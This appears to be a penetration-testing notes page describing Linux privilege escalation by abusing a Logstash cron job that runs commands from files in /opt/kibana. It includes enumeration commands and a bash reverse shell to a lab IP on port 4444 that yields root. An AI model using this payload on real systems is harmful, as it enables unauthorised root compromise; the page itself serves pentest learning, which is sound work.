---
title: "Logstash Cron Job Abuse | Linux Privilege Escalation"
description: >-
  Cron Jobs (Logstash) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: clock
layout:
  title:
    visible: true
---

# Logstash Cron Job

## What It Is

Cron jobs create privilege escalation paths when recurring root tasks execute writable scripts, unsafe relative paths, or vulnerable processors. The key is to prove that a low-privileged user controls something that a privileged scheduled task will run. This specific page focuses on **Cron Jobs (Logstash)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
cat /etc/crontab
ls -la /etc/cron.*
systemctl list-timers --all
```

## Examples

## Abusing Logstash

Search for all accessible files with user `kibana`:

```bash
find / -user kibana 2>/dev/null | grep -vE "usr|var|proc"
```

<figure><img src="../../.gitbook/assets/image (1190).png" alt="" width="563"><figcaption></figcaption></figure>

By accessing Logstash, we discover three configuration files:

* `filter.conf`
* `input.conf`
* `output.conf`

<figure><img src="../../.gitbook/assets/image (1191).png" alt=""><figcaption></figcaption></figure>

{% hint style="warning" %}
In summary, Logstash performs a cron job that checks every 10 seconds if a file named `logstash_*` exists in the `/opt/kibana/` directory. If a corresponding file is found and contains a command with a specific input, in the form:
{% endhint %}

`"message" => "Run/scommand/s:/s+%{GREEDYDATA:command}"`

<figure><img src="../../.gitbook/assets/image (1192).png" alt=""><figcaption></figcaption></figure>

To exploit this vulnerability, a file named `logstash_exec` is created in the `/opt/kibana/` directory with the following content:

```bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
```

Then we listen to port 4444, and we get root access.

<figure><img src="../../.gitbook/assets/image (1193).png" alt=""><figcaption></figcaption></figure>
